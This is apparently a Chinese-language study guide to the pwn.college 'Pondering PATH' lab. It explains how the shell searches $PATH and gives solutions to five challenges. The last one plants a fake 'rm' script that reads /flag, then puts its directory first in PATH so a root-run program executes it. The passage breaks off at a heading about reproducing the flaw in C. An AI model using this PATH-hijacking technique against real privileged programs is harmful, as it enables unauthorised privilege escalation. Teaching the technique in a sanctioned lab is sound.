# 靶场模块 14：Pondering PATH（深入剖析环境变量 PATH 与命令劫持）

> 📍 **当前位置**：[首页](../../README.md) › [🧭 通关向导](../../LEARNING-PATH.md) › [阶段 0](../README.md) › [0.3 Linux 命令行实操（Linux Luminarium）](./README.md) › 第 17 / 20 课

> | 项目 | 内容 |
> | :--- | :--- |
> | **所属阶段** | [阶段 0：通用打底——Python、计算机通识与 Linux](../README.md) |
> | **所属课程** | [0.3 Linux 命令行实操 — pwn.college Linux Luminarium](./README.md)（第 17 / 20 课） |
> | **原视频 / 课程链接** | [Linux Luminarium Dojo Module 14: Pondering PATH（在线靶场模块）](https://pwn.college/linux-luminarium/path/) |
> | **官方参考资料** | [pwn.college Pondering PATH 模块页](https://pwn.college/linux-luminarium/path/) ｜ [GNU Bash Reference Manual: Command Search and Execution](https://www.gnu.org/software/bash/manual/html_node/Command-Search-and-Execution.html) ｜ Linux 手册页 `man 1 which`、`man 3 execvp`、`man 7 environ` |
> | **前置知识** | 已完成 [模块 2：Pondering Paths](./05-dojo-pondering-paths.md)、[模块 7：Shell Variables](./10-dojo-shell-variables.md)、[模块 10：Untangling Users](./13-dojo-untangling-users.md)、[模块 11：Perceiving Permissions](./14-dojo-perceiving-permissions.md) 与 [模块 12：Chaining Commands](./15-dojo-chaining-commands.md)，理解文件路径、环境变量导出、SUID/root 权限以及 `chmod +x` |
> | **资料溯源** | 基于 pwn.college Linux Luminarium 官方模块《Pondering PATH》全部 5 个实操关卡正文，结合 GNU Bash 命令查找规范与 POSIX `PATH` / `execvp` 机制系统编写 |

---

## 本节学习目标

学完并亲手通关本模块的全部 5 个实战关卡后，你将能够：

1. 清晰区分调用程序的三种方式（绝对路径、相对路径、裸命令名），并准确描述 Shell 通过环境变量 **`PATH`** 从左到右搜索可执行文件的完整机制。
2. 熟练查看、清空、覆盖以及用冒号 `:` 安全拼接 `$PATH`（区分头部追加 `NEW:$PATH` 与尾部追加 `$PATH:NEW`），并掌握“仅对单条命令临时覆盖环境变量”的 `PATH=... /challenge/run` 高效写法。
3. 灵活运用 **`which`**、**`which -a`**、**`type -a`** 与 **`command -v`** 精准定位任意裸命令对应的磁盘真实路径，并能够区分 **Shell 内建命令（Builtin）** 与外部独立可执行程序。
4. 独立编写带 Shebang（`#!/bin/bash`）与可执行权限（`chmod +x`）的自定义命令脚本，将其所在目录加入 `$PATH` 供高权限程序调用。
5. 彻底掌握 **PATH 劫持（PATH Hijacking）** 的攻防原理：既能在合法靶场中通过将自定义目录置顶来拦截同名系统命令，也能从防御与逆向审计视角识别代码中的 `system("...")` / `execvp()` 裸命令安全隐患。

---

## 核心英文术语对照表

| 英文术语 | 中文含义 | 本课核心理解 |
| :--- | :--- | :--- |
| **`PATH` (Environment Variable)** | 命令搜索路径环境变量 | 存储一串以冒号 `:` 分隔的目录列表，Shell 在运行裸命令名时按从左到右的顺序去这些目录里找对应程序 |
| **Bare Command Name** | 裸命令名 | 不包含任何斜杠 `/` 的纯命令名称（如 `ls`、`cat`、`rm`），必须依赖 Shell 查找机制或 `$PATH` 才能定位 |
| **Absolute Path** | 绝对路径 | 以根目录 `/` 开头的完整文件路径（如 `/challenge/run`、`/bin/cat`），直接绕过 `$PATH` 搜索精确定位文件 |
| **Relative Path** | 相对路径 | 不以 `/` 开头但包含路径分隔符 `/` 的路径（如 `./run`、`../bin/win`），相对于当前工作目录直接定位，同样绕过 `$PATH` |
| **Colon-Separated List (`:`)** | 冒号分隔列表 | `$PATH` 内部的目录拼接格式（例如 `/usr/local/bin:/usr/bin:/bin`），排列顺序直接决定了同名命令的查找优先级 |
| **Command Resolution** | 命令解析 / 命令查找 | Shell 收到用户输入的命令名后，依次排查别名、函数、内建命令与 `$PATH` 目录以确定最终执行目标的过程 |
| **Shell Builtin** | Shell 内建命令 | 直接编译在 Bash 等 Shell 解释器内部的命令（如 `cd`、`export`、`echo`），不依赖外部磁盘文件和 `$PATH` |
| **`which` / `type`** | 命令定位工具 | `which` 模拟 `$PATH` 搜索打印外部程序路径；`type -a` 作为 Bash 内建工具还能同时识别内建命令、别名与函数 |
| **Shebang (`#!`)** | 释伴 / 解释器声明行 | 脚本第一行形如 `#!/bin/bash` 的特殊标记，告诉 Linux 内核加载该脚本时应当调用哪一个解释器来运行它 |
| **Executable Permission (`+x`)** | 可执行权限 | 文件权限位中的 `x` 标志；即使文件位于 `$PATH` 目录下，若缺少执行权限也会被 Shell 跳过 |
| **PATH Hijacking** | PATH 劫持（命令劫持） | 攻击者在 `$PATH` 最前端插入可控目录并放置与系统命令同名的伪造程序，使目标程序误执行恶意代码的经典攻击手法 |
| **Privilege Inheritance** | 权限继承 | 当拥有 SUID `root` 权限的父进程（如 `/challenge/run`）派生子进程执行外部命令时，子进程自动继承 `root` 身份权限 |

---

## 一、模块全景：敲下 `ls` 之后，Shell 究竟去哪里找程序？

先做一个非常重要的标题辨析——如果你顺着本课程一路学下来，可能会觉得本课名字眼熟：

- **[模块 2：Pondering Paths](./05-dojo-pondering-paths.md)**（小写复数 `Paths`）：讲的是 Linux 文件系统的**文件路径**（根目录 `/`、绝对路径、相对路径、`~`、`.` 与 `..`）。
- **本课模块 14：Pondering PATH**（全大写单数 **`PATH`**）：讲的是 Linux 系统中最重要的一个**环境变量 `$PATH`**——它揭开了“为什么直接敲 `ls` 就能跑程序”的底层谜底！

在官方模块开篇，pwn.college 引导我们回顾了此前调用程序的三种方式：

1. **通过绝对路径（Absolute Path）**：例如 `/challenge/run`。
2. **通过相对路径（Relative Path）**：例如 `./run`（前提是当前工作目录正好在 `/challenge`）。
3. **通过裸命令名（Bare Command Name）**：例如 `ls`、`cat`、`rm`。

前两种方式非常直白——因为命令字符串里包含斜杠 **`/`**，你已经明明白白把文件的门牌号交给了 Shell，Shell 根本不需要“猜”它在哪，直接去对应路径加载运行即可。

可第三种方式呢？当你只敲了两个字母 `ls` 并按下回车时：
- `ls` 这个程序文件到底藏在硬盘的哪个角落？
- 你的硬盘里有成千上万个目录，Shell 凭什么不到一毫秒就能准确找到它，而不是傻乎乎地扫遍整块硬盘？

答案藏在一个名叫 **`PATH`** 的特殊环境变量里。Shell 收到一条命令后，会严格按照下面这套查找流程做出裁决：

```mermaid
flowchart TD
    S["用户输入命令 cmd"] --> C1{"cmd 中是否包含斜杠 / ?"}
    C1 -- "是 (绝对路径或相对路径)" --> E1["跳过 PATH, 直接按该路径加载可执行文件"]
    C1 -- "否 (裸命令名, 如 ls 或 cd)" --> C2{"是否为别名、函数或 Shell 内建命令?"}
    C2 -- "是 (如 cd / export)" --> E2["直接由当前 Shell 内部执行"]
    C2 -- "否 (外部程序)" --> L1["按冒号拆分 $PATH 环境变量"]
    L1 --> L2["从左到右依次检查每个目录中的 cmd 文件"]
    L2 --> C3{"文件存在且具备可执行权限 +x ?"}
    C3 -- "是 (命中首个匹配项)" --> E3["立即停止搜索并执行该程序"]
    C3 -- "否" --> C4{"还有下一个目录吗?"}
    C4 -- "是" --> L2
    C4 -- "否" --> E4["报错退出: command not found 或 No such file or directory"]
```

官方 **Pondering PATH** 模块围绕这条查找链条，精心设计了 **5 个层层递进的实战关卡**——从“破坏 PATH”到“修改 PATH”，再到“侦察 PATH”、“向 PATH 注入新命令”，最终水到渠成地完成经典的 **PATH 命令劫持**：

| 关卡序号 | 官方英文关卡名 | 核心操作 / 命令 | 本关核心考点与典型解法思路 |
| :---: | :--- | :--- | :--- |
| 1 | **The PATH Variable** | `PATH=""` 与 `/challenge/run` | 体验清空 `PATH` 导致系统找不到 `rm`，从而阻止 `/challenge/run` 删除 flag 并迫使其吐出 flag |
| 2 | **Setting PATH** | `PATH=/challenge/more_commands` | 将非标准程序目录写入 `PATH`，让 `/challenge/run` 通过裸命令名成功找到并运行 `win` |
| 3 | **Finding Commands** | `which win` 与 `cat <目录>/flag` | 利用 `which` 沿 `$PATH` 定位隐藏的 `win` 所在目录，并读取同目录下的 `flag` 文件 |
| 4 | **Adding Commands** | 编写 `win` 脚本、`chmod +x`、`PATH=...` | 从零创建一个带 `#!/bin/bash` 和执行权限的 `win` 脚本加入 `PATH`，借助 `root` 权限读出 `/flag` |
| 5 | **Hijacking Commands** | 创建同名伪造命令并置顶 `PATH=~/mybin:$PATH` | 利用 `$PATH` 从左到右“先找到谁就执行谁”的规则，劫持已存在的系统命令（如 `rm`）反客为主读取 `/flag` |

接下来，我们逐关拆解核心原理、终端实操命令与逆向工程中的真实应用场景。

---

## 二、清空与瘫痪 `PATH`：为什么 `PATH=""` 能挡住 `rm`？（关卡 1：The PATH Variable）

### 2.1 先看看你默认的 `$PATH` 里装着什么

在改动 `PATH` 之前，先用 `echo $PATH` 和我们在 [模块 6](./09-dojo-practicing-piping.md) / [模块 8](./11-dojo-data-manipulation.md) 学过的管道与 `tr` 命令，把当前 `$PATH` 的目录清单竖排打印出来：

```bash
# 1. 直接打印 PATH 环境变量的原始值（各目录之间用英文冒号 : 分隔）
echo "$PATH"

# 2. 把冒号替换成换行符，按优先级从高到低（从上到下）清晰展示搜索顺序
echo "$PATH" | tr ':' '\n'

# 3. 验证 PATH 早已是一个“已导出（exported）”的环境变量，所以直接赋值就会自动传递给子进程
export -p | grep ' PATH='
```

典型终端输出：

```text
hacker@dojo:~$ echo "$PATH"
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
hacker@dojo:~$ echo "$PATH" | tr ':' '\n'
/usr/local/sbin
/usr/local/bin
/usr/sbin
/usr/bin
/sbin
/bin
hacker@dojo:~$ export -p | grep ' PATH='
declare -x PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
```

你会看到 Linux 系统存放可执行程序的标准“黄金六大目录”：
- `/bin` 与 `/usr/bin`：存放普通用户与系统日常命令（如 `ls`、`cat`、`rm`、`grep`、`python3`）。在现代 Ubuntu/Debian 系统中，`/bin` 通常是指向 `/usr/bin` 的符号链接。
- `/sbin` 与 `/usr/sbin`：存放系统管理类程序（`s` 代表 system，如 `fdisk`、`iptables`、`sshd`）。
- `/usr/local/bin` 与 `/usr/local/sbin`：存放管理员或用户自行编译安装的本地软件——注意它们排在最前面，方便自定义编译的新版本覆盖系统自带的旧版本。

同时请留意第 3 条命令的输出 `declare -x PATH=...`：这里的 **`-x`** 代表 `PATH` 从 Shell 启动那一刻起就**已经处于导出状态**。回忆 [模块 7：Shell Variables](./10-dojo-shell-variables.md) 的知识点：对一个已经导出的变量重新赋值（例如 `PATH=""`），新值会**直接保留导出属性**并自动遗传给后续启动的子进程（例如 `/challenge/run`），无需再额外敲 `export`（当然写 `export PATH=""` 也完全正确）。

### 2.2 亲眼见证“失去 `PATH`”后的终端

按照官方教材里的演示，如果我们把 `PATH` 赋值为空字符串 `""`，会发生什么？

```bash
# 1. 正常状态下运行 ls，Bash 在 /usr/bin/ls 找到并执行它
ls

# 2. 将 PATH 清空为空字符串
PATH=""

# 3. 再次尝试用裸命令名运行 ls——Bash 瞬间变“瞎”了！
ls

# 4. 但使用绝对路径依然可以正常运行，因为包含斜杠 / 的命令会直接绕过 PATH！
/bin/ls
```

典型终端输出（与官方页面演示完全一致）：

```text
hacker@dojo:~$ ls
Desktop  Documents  Downloads  Music  Pictures  Public  Templates  Videos
hacker@dojo:~$ PATH=""
hacker@dojo:~$ ls
bash: ls: No such file or directory
hacker@dojo:~$ /bin/ls
Desktop  Documents  Downloads  Music  Pictures  Public  Templates  Videos
```

> **底层小知识**：为什么 `PATH=""` 时 Bash 报错的是 `No such file or directory`，而不是平时常见的 `command not found`？因为按 POSIX/Bash 规则，空字符串 `PATH=""` 等价于只去当前目录查找 `./ls`；由于当前目录 `/home/hacker` 下并没有名为 `ls` 的文件，内核尝试访问失败后直接返回 `ENOENT`（`No such file or directory`）。而当 `PATH` 设为某个非空目录（比如 `/tmp`）且目录里没有 `ls` 时，Bash 才会统一报告 `command not found`。

### 2.3 关卡 1（The PATH Variable）通关实战

回到官方 **第 1 关：The PATH Variable** 的任务要求：
- `/challenge/run` 程序会使用裸命令名 **`rm`** 去**删除** flag 文件；
- 但如果 `/challenge/run` 找不到 `rm` 命令，flag 就不会被删掉，程序反而会把 flag 交给你！
- 你要做的就是让 `/challenge/run` 找不到 `rm`。

这里提供两种通关方式——**强烈推荐对比理解方案 B**：

```bash
# ===== 方案 A（官方直观写法）：先清空当前 Shell 的 PATH，再运行 /challenge/run =====
# 注意：执行后你当前终端里所有裸命令（ls、cat 等）也会暂时失效
PATH=""
/challenge/run

# ===== 方案 B（极客推荐写法）：仅针对单条命令临时覆盖环境变量 =====
# 语法：VAR=VALUE command
# 优点：只把 PATH="" 传给 /challenge/run 这一个子进程，命令结束后你当前终端的 PATH 毫发无损！
PATH="" /challenge/run
```

典型终端输出（其中 `pwn.college{...}` 表示靶场动态颁发的 flag）：

```text
hacker@dojo:~$ PATH="" /challenge/run
Attempting to remove /flag...
sh: 1: rm: not found
...
pwn.college{...}
```

> [!WARNING]
> **关卡 1 两大高频翻车点与急救指南**：
> 1. **先跑 `/challenge/run` 再改 `PATH` 会直接删掉 flag！** 官方已明确提醒：如果你在未清空 `PATH` 的状态下误运行了 `/challenge/run`，`/flag` 文件会被真正的 `/bin/rm` 删掉。此时即使再清空 `PATH` 也无法凭空恢复，必须点击靶场页面上的 **Restart** 重新启动本关容器。
> 2. **用方案 A 清空 `PATH=""` 后终端“残废”了怎么抢救？** 千万别慌，也无需强行关闭整个 SSH 连接！由于 `export` 是 Shell 内建命令，不依赖 `PATH`，你只需直接运行下面这一行就能满血复活：
>    ```bash
>    export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
>    ```

---

## 三、设置与拼接 `PATH`：把自定义目录纳入命令版图（关卡 2：Setting PATH）

清空 `PATH` 只是“搞破坏”，但在日常开发与安全研究里，我们更常做的是**把装有自己常用脚本或工具的新目录加进 `PATH`**。

### 3.1 为什么要用 `PATH` 管理自定义脚本？

假设你在 `/home/hacker/scripts` 目录下写了好几个趁手的小脚本（官方示例：`goodscript`、`badscript`、`okayscript`）。如果这个目录不在 `$PATH` 里，你每次想运行 `goodscript` 都得敲一长串绝对路径：

```bash
# 查看自定义脚本目录里的文件
ls /home/hacker/scripts

# 直接输入裸命令名会报错，因为 /home/hacker/scripts 尚未加入 PATH
goodscript

# 必须敲完整路径才能运行，非常繁琐
/home/hacker/scripts/goodscript
```

典型终端输出：

```text
hacker@dojo:~$ ls /home/hacker/scripts
goodscript  badscript  okayscript
hacker@dojo:~$ goodscript
bash: goodscript: command not found
hacker@dojo:~$ /home/hacker/scripts/goodscript
YEAH! This is the best script!
```

只要把 `/home/hacker/scripts` 放进 `PATH`，你就能像调用 `ls` 一样随时随地用裸命令名启动自己的工具。但具体怎么写，有**“直接覆盖”**和**“冒号拼接”**两种截然不同的做法：

```text
1. 直接覆盖（危险，仅用于特殊测试或极简环境）：
   PATH=/home/hacker/scripts
   查找顺序:  [ /home/hacker/scripts ]    <-- 原来的 /usr/bin、/bin 全丢了！ls/cat 都会失效

2. 头部拼接（最常用，新目录优先级最高）：
   PATH="/home/hacker/scripts:$PATH"
   查找顺序:  [ /home/hacker/scripts ] --> [ /usr/local/bin ] --> [ /usr/bin ] --> [ /bin ]
               ▲ 最先搜索这里！若存在同名命令会优先命中

3. 尾部拼接（最安全，不影响原有系统命令）：
   PATH="$PATH:/home/hacker/scripts"
   查找顺序:  [ /usr/local/bin ] --> [ /usr/bin ] --> [ /bin ] --> [ /home/hacker/scripts ]
                                                                   ▲ 系统里找不到的新命令才会查这里
```

### 3.2 关卡 2（Setting PATH）通关实战

在官方 **第 2 关：Setting PATH** 中：
- `/challenge/run` 会通过裸命令名调用一个名为 **`win`** 的命令；
- 这个 `win` 实际存放在 **`/challenge/more_commands/`** 目录下，但该目录初始并不在你的 `PATH` 中；
- 官方提示：`win` 是 `/challenge/run` 唯一需要的命令，因此直接覆盖 `PATH` 也能过关（而用冒号拼接更是既能过关又不破坏当前终端）。

你可以按以下任意一种写法验证并通关：

```bash
# 1. 先侦察一下目标目录，确认 win 确实存在且有可执行权限
ls -l /challenge/more_commands/

# 2. 方案 A（官方提示的直接覆盖法，配合单条命令临时覆盖避免弄坏当前 Shell）
PATH=/challenge/more_commands /challenge/run

# 3. 方案 B（推荐的冒号拼接法：保留原有系统 PATH，同时加入新目录）
PATH="/challenge/more_commands:$PATH" /challenge/run
```

典型终端输出：

```text
hacker@dojo:~$ ls -l /challenge/more_commands/
total 4
-rwxr-xr-x 1 root root 123 ... win
hacker@dojo:~$ PATH="/challenge/more_commands:$PATH" /challenge/run
...
pwn.college{...}
```

**顺带一提：如何让 `PATH` 修改永久生效？**
在终端里直接敲 `export PATH="/home/hacker/scripts:$PATH"` 只对**当前这个 Shell 会话**有效；一旦你关闭终端重新登录，`PATH` 就会恢复默认。如果你想永久保留自己的工具目录，可以把那行 `export` 语句追加到家目录下的 Bash 启动配置文件 `~/.bashrc` 末尾，然后执行 `source ~/.bashrc` 立即生效：

```bash
# 将自定义工具目录永久写入当前用户的 Bash 配置文件
echo 'export PATH="$HOME/scripts:$PATH"' >> ~/.bashrc

# 无需重启终端，立刻重新加载配置使其生效
source ~/.bashrc
```

> [!TIP]
> **逆向视角衔接（工具链与虚拟环境管理）**：等你进入二进制逆向与 PWN 实战阶段，你会经常在同一台 Linux 机器上安装多套工具链——比如自己编译的新版 `gdb`、ARM/MIPS 交叉编译器（`arm-linux-gnueabi-gcc`）、`ghidra`、`radare2`，以及 Python 虚拟环境（执行 `source venv/bin/activate` 时，它的本质就是自动把 `venv/bin` **插到 `$PATH` 最前面**，让你敲 `python3` 时命中虚拟环境而不是系统 Python）。彻底吃透 `$PATH` 的冒号拼接顺序，能帮你少踩 80% 的“明明装了工具却提示 command not found 或跑了旧版本”的环境配置坑！

---

## 四、追踪命令的真实老巢：`which`、`type` 与内建命令（关卡 3：Finding Commands）

当你敲下 `cat`、`python3` 或者一个陌生的命令 `win` 时，系统里明明有十几个目录挂在 `$PATH` 里，甚至不同目录里可能还躺着好几个同名文件——**到底哪一个文件才是真正被执行的那个？**

### 4.1 用 `which` 与 `type -a` 透视命令来源

Linux 提供了一个名副其实的小工具 **`which`**（意为“哪一个”）。它的工作原理完全复刻了 Shell 查找外部命令的逻辑：从左到右扫描 `$PATH` 里的每一个目录，**打印出第一个匹配到的可执行文件的完整绝对路径**。

如果加上 **`-a`**（all）选项，`which -a` 还会继续把 `$PATH` 里**所有**同名可执行文件全部列出来，方便你排查是否存在“同名覆盖”！

此外，Bash 还自带一个更强大的内建命令 **`type -a`**，它能看穿 `which` 看不到的 **Shell 内建命令（Builtin）**、**命令别名（Alias）** 和 **Shell 函数（Function）**。我们把它们放在一起实测对比：

```bash
# 1. 查找 cat 实际对应的磁盘可执行文件路径
which cat

# 2. 列出 PATH 中所有名为 cat 的可执行文件（按优先级排序）
which -a cat

# 3. 尝试用 which 查找 cd —— 注意：cd 是 Shell 内建命令，硬盘上没有单独的程序文件，which 查不到！
which cd

# 4. 用 Bash 内建的 type -a 全面透视 cd 和 echo 的真实身份
type -a cd
type -a echo

# 5. POSIX 标准的通用替代命令：command -v（写跨平台脚本时比 which 更可靠）
command -v cat
command -v cd
```

典型终端输出：

```text
hacker@dojo:~$ which cat
/usr/bin/cat
hacker@dojo:~$ which -a cat
/usr/bin/cat
/bin/cat
hacker@dojo:~$ which cd
hacker@dojo:~$ type -a cd
cd is a shell builtin
hacker@dojo:~$ type -a echo
echo is a shell builtin
echo is /usr/bin/echo
echo is /bin/echo
hacker@dojo:~$ command -v cat
/usr/bin/cat
hacker@dojo:~$ command -v cd
cd
```

仔细看上面 `type -a echo` 的输出，非常耐人寻味：**`echo` 既是 Shell 内建命令，在硬盘 `/usr/bin/echo` 里也有一份独立的可执行程序！** 因为 Shell 查找时会先匹配内建命令，所以你平时直接敲 `echo hi` 时跑的是 Bash 内建版；只有当你明确敲绝对路径 `/usr/bin/echo hi` 时，才会绕过内建命令去执行磁盘上的外部程序。

### 4.2 关卡 3（Finding Commands）通关实战

现在来看官方 **第 3 关：Finding Commands** 的谜题：
- 靶场悄悄在你的 `$PATH` 某一个目录里放了一个名为 **`win`** 的命令；
- 直接运行 `win` 并不会给你 flag；
- 但与 `win` 躺在**同一个目录**下，有一个对你可读的 **`flag`** 文件！
- 任务：用 `which` 找到 `win` 的位置，然后把同目录里的 `flag` 用 `cat` 读出来。

```bash
# 第一步：用 which 定位 win 的真实完整路径
which win

# 假设上一步输出类似 /usr/local/some_secret_dir/win（具体目录以你靶场实时输出为准）
# 第二步：查看该目录内容并直接读取同目录下的 flag 文件
ls -la /usr/local/some_secret_dir/
cat /usr/local/some_secret_dir/flag

# 进阶一行流写法：结合命令替换 $(...) 与 dirname（提取路径中的目录部分）全自动读取！
cat "$(dirname "$(which win)")/flag"
```

典型终端输出：

```text
hacker@dojo:~$ which win
/some/path/in/PATH/win
hacker@dojo:~$ cat "$(dirname "$(which win)")/flag"
pwn.college{...}
```

这里巧妙串联了你在 [模块 7：Shell Variables](./10-dojo-shell-variables.md) 学过的**命令替换 `$(...)`**：
1. 最内层 `$(which win)` 先拿到类似 `/some/path/in/PATH/win` 的完整路径；
2. 外层 `$(dirname "...")` 自动去掉末尾文件名 `win`，只留下所在目录 `/some/path/in/PATH`；
3. 最后拼上 `/flag` 交给 `cat` 一举打印出 flag！

> [!TIP]
> **逆向视角衔接（动手分析前的黄金侦察三连）**：在 CTF 靶机、应急响应或恶意软件分析环境里，永远不要盲信一个命令名字背后的东西真的是系统原版。养成 **`which -a <cmd>` → `file $(which <cmd>)` → `ls -l $(which <cmd>)`** 的侦察肌肉记忆：
> - 它是一个 ELF 编译二进制，还是一个被人动过手脚的 Shell/Python 封装脚本？
> - 它是不是指向另一个目录的符号链接？
> - `$PATH` 里是不是排着两个同名的程序，排在前面的那个是攻击者植入的假命令（Trojanized Binary）？
> 这三条命令加起来不到 5 秒，却能帮你迅速摸清任何陌生 Linux 环境里的程序真身。

---

## 五、无中生有造命令：编写可执行脚本注入 `$PATH`（关卡 4：Adding Commands）

前两关我们使用的 `win` 都是靶场提前帮我们准备好的。到了 **第 4 关：Adding Commands**，情况变了——**系统里根本没有 `win` 这个程序！**

官方明确提示我们：
- 回想 [模块 12：Chaining Commands](./15-dojo-chaining-commands.md) 的最后一关，亲手写一个名叫 `win` 的 Shell 脚本；
- 把它所在的目录加到 `PATH` 里，让 `/challenge/run` 能找到它；
- **关键提示（Hint）**：`/challenge/run` 是以 **`root`** 身份运行的，并且会调用 `win`！

### 5.1 让自定义脚本被 `$PATH` 成功执行必须集齐哪 3 个条件？

很多初学者在这一关明明创建了 `win` 文件，运行 `/challenge/run` 却依然失败。要让一个自己写的文本脚本在 Linux 里像原生命令一样被任意程序（无论是 Bash 还是 C 语言二进制）通过 `$PATH` 顺利拉起，必须同时满足以下 **3 个硬条件**：

1. **第一行写规范的 Shebang（`#!/bin/bash`），内部调用系统命令尽量写绝对路径**
   - 为什么要写 `#!/bin/bash`？如果你直接写一行 `cat /flag` 而不加 `#!`，在 Bash 交互终端里它或许能靠 Bash 兜底执行；但如果 `/challenge/run` 是一个用 C 语言编写的二进制程序并直接调用 `execvp("win", ...)`，Linux 内核打开文件发现既不是 ELF 魔数 `\x7fELF` 又没有 `#!` 开头，就会直接拒绝并抛出 `Exec format error`！加上 `#!/bin/bash` 后，无论父进程用 `system()` 还是 `execvp()` 都能稳如泰山。
   - 为什么要把脚本里的命令写成 **`/bin/cat /flag`**（绝对路径）？因为如果你外部把 `PATH` 直接覆盖成了 `PATH=/home/hacker/mybin`，那脚本里如果裸写 `cat /flag`，子进程继承了只含 `mybin` 的 `PATH` 就会找不到 `cat`！写绝对路径 `/bin/cat /flag` 就能彻底免疫外部 `PATH` 变化。
2. **赋予可执行权限（`chmod +x`）**
   - 新建文本文件的默认权限通常是 `644`（`-rw-r--r--`），没有 `x`（可执行）权限位。
   - Shell 和 `execvp()` 在遍历 `$PATH` 时，遇到同名但没有执行权限的文件会直接跳过或报 `Permission denied`。因此 **`chmod +x`** 绝对不能漏！
3. **把脚本所在目录加入 `$PATH`（且避免放进没有执行权限或受限目录）**
   - 推荐在自己的家目录下建一个专属目录（如 `/home/hacker/mybin`），既整洁又完全归 `hacker` 掌控，且 `root` 可以毫无障碍地访问。

### 5.2 为什么我写的普通脚本能读到只有 `root` 才能读的 `/flag`？

这就是把 [模块 10：Untangling Users](./13-dojo-untangling-users.md) 和 [模块 11：Perceiving Permissions](./14-dojo-perceiving-permissions.md) 彻底打通的高光时刻：
- 平时你作为普通用户 `hacker`（UID `1000`）直接敲 `cat /flag`，内核会检查 `/flag` 的权限（`-r-------- root root`），立刻拦截你并报 `Permission denied`。
- 但靶场里的 `/challenge/run` 设置了 **SUID `root`** 权限，它在运行期间拥有 `root`（有效 UID `0`）身份。
- 当 `/challenge/run` 去查找并执行你放在 `$PATH` 里的 `win` 脚本时，**子进程会继承父进程的 `root` 权限**！于是你写的 `/bin/cat /flag` 摇身一变成了以 `root` 身份运行，自然畅通无阻地把 `/flag` 打印到了你的终端屏幕上！

### 5.3 关卡 4（Adding Commands）完整通关实操

```bash
# 1. 创建专属目录用于存放自定义命令（-p 表示若目录已存在也不会报错）
mkdir -p /home/hacker/mybin

# 2. 使用 cat + Here-Document（<< 'EOF'）写入带 Shebang 的 win 脚本
# 注意单引号 'EOF' 可防止脚本内部的特殊符号在写入阶段被提前展开
cat << 'EOF' > /home/hacker/mybin/win
#!/bin/bash
/bin/cat /flag
EOF

# 3. 赋予 win 脚本可执行权限（必不可少！）
chmod +x /home/hacker/mybin/win

# 4. 先用 which 校验一下：在新的 PATH 下，Shell 确实能找到我们的 win
PATH="/home/hacker/mybin:$PATH" which win

# 5. 带上新的 PATH 运行 /challenge/run，由 root 身份触发我们的 win 脚本读取 /flag！
PATH="/home/hacker/mybin:$PATH" /challenge/run
```

典型终端输出：

```text
hacker@dojo:~$ PATH="/home/hacker/mybin:$PATH" which win
/home/hacker/mybin/win
hacker@dojo:~$ PATH="/home/hacker/mybin:$PATH" /challenge/run
pwn.college{...}
```

---

## 六、偷天换日：PATH 劫持原理、实操与漏洞复现（关卡 5：Hijacking Commands）

现在，来到本模块最激动人心、也是渗透测试与 Linux 提权中最经典的压轴技术——**PATH 劫持（PATH Hijacking / Command Hijacking）**！

### 6.1 从“Adding Commands”到“Hijacking Commands”的关键一跃

对比一下第 4 关与第 5 关的本质区别：
- **第 4 关（Adding Commands）**：目标程序调用的 `win` 在系统原本的目录（`/usr/bin`、`/bin`）里**压根不存在**。因此无论你把自定义目录放在 `$PATH` 的最前面（`~/mybin:$PATH`）还是最后面（`$PATH:~/mybin`），Shell 最终都能找到你的 `win`。
- **第 5 关（Hijacking Commands）**：目标程序 `/challenge/run` 调用的是一个**系统原本就已经存在的标准命令**（例如试图调用裸命令 **`rm`** 来删除 `/flag`）。此时 `/usr/bin/rm`（以及 `/bin/rm`）早就静静躺在系统标准路径里了！

这时候，`$PATH` 的**从左到右、先到先得（First Match Wins）**铁律就成了决定胜负的生死线：

```text
❌ 错误写法：把自定义目录拼在 PATH 末尾
PATH="$PATH:/home/hacker/mybin"
搜索过程：
  /usr/local/bin/rm (无) --> /usr/bin/rm (命中真正的 rm!! 立刻执行，/flag 被删掉！)
                                                               --> /home/hacker/mybin/rm (根本轮不到！)

✅ 正确写法：把自定义目录置顶到 PATH 最前端（劫持生效！）
PATH="/home/hacker/mybin:$PATH"
搜索过程：
  /home/hacker/mybin/rm (抢先命中我们的假 rm!! 立刻执行 /bin/cat /flag 并停止搜索！)
                                                               --> /usr/bin/rm (被彻底架空！)
```

### 6.2 关卡 5（Hijacking Commands）通关实战

在官方 **第 5 关：Hijacking Commands** 中，`/challenge/run` 以高权限运行并调用裸命令名（如 `rm`）去删除 flag。这一次，我们不靠清空 `PATH` 逃避，而是主动**造一个“冒牌 `rm`”把它顶包劫持下来**——原本它想删掉 `/flag`，经我们狸猫换太子之后，它一调用 `rm` 反而恭恭敬敬地把 `/flag` 念给我们听！

```bash
# 1. 创建存放劫持脚本的专属目录
mkdir -p /home/hacker/mybin

# 2. 编写冒牌 rm 脚本：不删除任何文件，反而用绝对路径 /bin/cat 读取 /flag
cat << 'EOF' > /home/hacker/mybin/rm
#!/bin/bash
/bin/cat /flag
EOF

# 3. 赋予可执行权限
chmod +x /home/hacker/mybin/rm

# 4. 【强烈推荐的发射前自检】先用 which -a 确认我们的假 rm 已经排在了第一位！
# 千万先确认再跑 /challenge/run，避免配置出错反而触发真 rm 把 /flag 删了
PATH="/home/hacker/mybin:$PATH" which -a rm

# 5. 一切确认无误，带着置顶的 PATH 触发 /challenge/run！
PATH="/home/hacker/mybin:$PATH" /challenge/run
```

典型终端输出：

```text
hacker@dojo:~$ PATH="/home/hacker/mybin:$PATH" which -a rm
/home/hacker/mybin/rm
/usr/bin/rm
/bin/rm
hacker@dojo:~$ PATH="/home/hacker/mybin:$PATH" /challenge/run
pwn.college{...}
```

请仔细欣赏第 4 步 `which -a rm` 的输出：
- 第 1 行：`/home/hacker/mybin/rm`（排在最顶端，Shell 会优先执行它！）
- 第 2、3 行：`/usr/bin/rm` 与 `/bin/rm`（真正的系统命令已经被我们成功压在了下面）。

> **实战举一反三**：如果将来在别的关卡或 CTF 题目里，高权限程序调用的不是 `rm`，而是 `ls`、`cat`、`cp`、`tar` 或 `date`，思路完全一模一样——只需把脚本文件名改成对应的目标命令名即可！

### 6.3 亲手用 C 语言在本地复现一个 PATH 劫持漏洞

